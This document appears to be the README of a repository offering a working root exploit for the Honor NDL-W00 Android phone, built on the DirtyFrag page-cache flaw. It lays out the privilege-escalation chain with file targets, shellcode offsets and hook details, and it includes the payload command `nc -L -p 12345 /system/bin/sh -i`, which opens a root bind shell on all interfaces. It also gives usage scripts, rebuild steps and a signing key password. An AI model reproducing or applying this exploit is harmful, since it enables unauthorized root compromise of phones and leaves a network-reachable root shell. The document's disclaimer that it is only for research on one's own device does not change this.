# DirtyFrag-NDL-W00 · 荣耀 NDL-W00 root shell PoC

> 状态：✅ 已取得 uid=0 root shell（2026-12-26 实测通过）
>
> ⚠️ **SELinux 没有关闭**：仍为 Enforcing。交付的是「uid=0 + 全 CapEff，但 SELinux 域被限制在 `u:r:shell:s0`」的受限 root shell，详见下文「权限边界」。

## 设备 / 环境

| 项目 | 值 |
| --- | --- |
| 机型 | 荣耀 NDL-W00（高通 SM6225 / bengal） |
| 系统 | Android 14 / MagicOS 8.0.0.570，`user` 构建，`ro.debuggable=0` |
| 内核 | `5.15.149-android13-8-gc3acd08bd6a7` |
| SELinux | Enforcing（`CONFIG_SECURITY_SELINUX_DEVELOP=y`，但 user 构建 + 策略禁止 `setenforce`） |
| 其他 | bootloader 锁；无 `su`；`CONFIG_MODULE_SIG_FORCE=y`（insmod 被拒） |

## 提权链（一页版）

1. **DirtyFrag（CVE-2026-43284）**：AES-CBC ESP 解密直写页缓存（splice/vmsplice），可改写只读文件的页缓存。入口是改包后的 APK `df.root`。
2. **改写目标**（上游 v1.19 自带逻辑）：
   - `/apex/com.android.runtime/bin/crash_dump64` ← splicehelper（1408B）
   - `/vendor/lib64/libbinderdebug.so` ← `dfroot.ko`（13504B）
   - `/system/lib64/libc++.so+0xacb20` ← 本仓库自定义 shellcode（464B 区：区首 `0x90` 为原版常量前缀，payload 从 `+0x90` 起，代码+字符串必须 ≤ `0x1c8`）；`+0x66d00` ← 16B trampoline 跳 `+0x66d04`
3. **Hook 点**：`_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_`（`libc++.so+0x66d04`）。触发方式：app fork 子进程 → init 收到 SIGCHLD，主线程在 libc++ ostream 路径上进入该 ctor。
   - **关键修复**：ctor 被 no-op 后 sentry 的 `__os_` 为空，调用方失败分支 / 析构 `sentryD1` 会解引用 NULL → init SIGSEGV → `kill_init` → `AP_S_PANIC` 重启。修复：hook 入口先写 `strb wzr,[x0]; str x1,[x0,#8]`（`__ok_=false`、`__os_=&os`），让调用方安全走失败分支。
   - **尺寸约束**：`libdfroot.so` 的 host 代码在 patch 时会把 payload 尾部 8 字节（`payload+0x1c8..0x1cf`）覆写成“原指令字 + 跳回指令”，所以 payload 必须全部落在 `0x1c8` 之前（当前 265B）。
4. **shellcode 逻辑**（`exploit/payload.S`）：
   - `gettid()==1`（init 主线程）才继续；
   - `openat("/dev/df", O_WRONLY|O_CREAT|O_EXCL, 0600)` 作一次性 guard（每次开机只触发一次）；
   - `clone(SIGCHLD)` 出子进程（init 域、uid=0）；
   - 子进程：写 `/proc/self/attr/exec` = `u:r:shell:s0`（`setexeccon`；init 域策略允许 `setexec` 且 `allow init shell (process transition)`）；
   - `execve("/system/bin/sh", ["sh","-c","/system/bin/nc -L -p 12345 /system/bin/sh -i"], NULL)`；
   - `shell` 域属于 `netdomain`，允许 `tcp_socket bind/listen/accept`；`nc -L` 在 `0.0.0.0:12345` 监听，**每个连接起一个 uid=0 的 `/system/bin/sh -i`**。
5. **实测**：点击触发后约 1 秒监听就绪（`/proc/net/tcp6` 出现 `…:3039 … 0A … uid 0`），整机存活无 panic；app 10 秒后 timeout 的清理只恢复 libc++ 页，**root 进程（PPID=1）继续存活直到重启**。

## 用法 A：手机端 · MT管理器一键（`device/mt_root.sh`）

1. 安装 `exploit/DirtyFrag-root.apk`（v1.19 改包，测试证书重签）。
2. 把 `device/mt_root.sh` 拷到手机任意目录（如 Download）。
3. MT管理器里点击 `mt_root.sh` → 执行（或在 MT 终端 `sh /sdcard/.../mt_root.sh`）：
   - **不带参数**：若已监听直接进 root shell；未监听则自动「拉起 df.root → 点“开始提权” → 1.4s 后点“确认提权” → 轮询 12345 端口 → 进入 root shell」。
   - **带命令**：`sh mt_root.sh 'id; getenforce'` 执行命令并打印输出后退出。
4. 触发前提（仅首次需要）：屏幕**已解锁**停留在桌面、DirtyFrag 已安装；每次开机只能触发一次，重启后重新运行脚本即可。

脚本实现要点：监听判定 `awk '$2 ~ ":3039$" && $4=="0A"' /proc/net/tcp /proc/net/tcp6`；按钮坐标按 `wm size` 由 1200×1920 下的 (600,1752) 等比缩放；`/dev/df` 已存在且无监听时提示“本次开机已触发过，请重启手机”。

## 用法 B：主机 adb（`host/root_shell.sh`）

```bash
./host/root_shell.sh [adb序列号]       # adb forward tcp:23456 → 设备 tcp:12345，交互 shell
printf 'id\n' | ./host/root_shell.sh   # 管道批量命令
```

## 实测输出

```
uid=0(root) gid=0(root) groups=0(root),3009(readproc) context=u:r:shell:s0
u:r:shell:s0
Uid: 0 0 0 0    Gid: 0 0 0 0    CapEff: 000001ffffffffff
getenforce → Enforcing
```

日志证据见 `docs/log_evidence.txt`，完整诊断过程见 `docs/NDL-W00_root_诊断报告.md`。

## 权限边界（重要）

| 能力 | 状态 |
| --- | --- |
| uid=0 + CapEff 全满 | ✅ |
| SELinux 关闭 | ❌ 仍 Enforcing。`setenforce 0` → `Invalid argument`；直接写 `/sys/fs/selinux/enforce` → 被 SELinux 拒绝（整份策略**没有任何** `(allow … (security (setenforce)))` 规则，且为 user 构建） |
| 当前域 | `u:r:shell:s0`（带 `netdomain`/`appdomain` 属性），shell 域**没有任何 capability allow** → `dac_override` 等被拒 |
| 读 `/data/system` 等 | ❌ Permission denied |
| 写 `/data/local/tmp`（目录属 `shell:shell 0771`） | ❌ 无 `dac_override`，写不进去 |
| `rm /dev/df`、`setprop` 普通属性、`kill init` | ❌ 被 SELinux 拒绝 |
| TCP 联网/监听、`setprop debug.*`、读 `/proc`、起进程 | ✅ |

> 想要更宽权限（`dac_override`/`sys_admin`/mount 等）需要让 **init 域 uid=0** 进程直接提供 shell。但实测 init 域 `socket(AF_INET)` 会被 SELinux 拒（`tclass=tcp_socket create`），需另找交付通道（例如 init 域 unix socket + shell 域连接，策略中已有 `allow shell init (unix_stream_socket (connectto))`）。本仓库当前版本未做这一步。

## 重新触发

- 监听在**本次开机**内有效，可反复连接；**重启后监听消失**。
- 重新触发：重启 → 解锁屏幕 → 运行 `mt_root.sh`（或手动安装 APK 后点“开始提权/确认提权”）。`/dev/df` 一次性 guard 会在重启后清空。

## 目录

```
device/mt_root.sh            MT管理器/终端一键脚本（触发 + 进 root shell + 命令模式）
host/root_shell.sh           主机 adb forward 接入脚本
exploit/payload.S            AArch64 shellcode（v5，265B）
exploit/build.sh             从 v1.19 重建 libdfroot.so + DirtyFrag-root.apk
exploit/DirtyFrag-root.apk   已签名改包（实测安装版本）
exploit/DirtyFrag-v1.19.apk  上游原始 APK（重建基线）
exploit/libdfroot.so         已写入 payload 的库（与 APK 内一致）
exploit/signing/pwn.jks      测试签名密钥（别名 pwn / 密码 pwnpass，仅 PoC）
docs/NDL-W00_root_诊断报告.md  诊断报告
docs/log_evidence.txt        关键日志证据
```

## 重建

```bash
cd exploit && ./build.sh
# 需要：llvm-mc / llvm-objcopy、python3、java、Android build-tools（zipalign / apksigner）
# 可用环境变量 ANDROID_BUILD_TOOLS 或第 1 个参数指定 build-tools 目录
```

`build.sh` 从 `DirtyFrag-v1.19.apk` 提取原版 `libdfroot.so`，把 `payload.S` 汇编后写入 `0x1df10` 起 464B 区（`0x90` 前缀 + payload + 零填充），重打包 + zipalign + apksigner（v3）。已验证重建产物中 `libdfroot.so` 与仓库 APK 内完全一致（sha256 `0343338e9ba4fea3…`）。

## 免责声明

仅供自有设备的安全研究与学习，请勿用于未授权设备。DirtyFrag 漏洞与原始 APK/模块归其原作者所有；本仓库仅包含针对 NDL-W00 的适配 payload、脚本与文档。
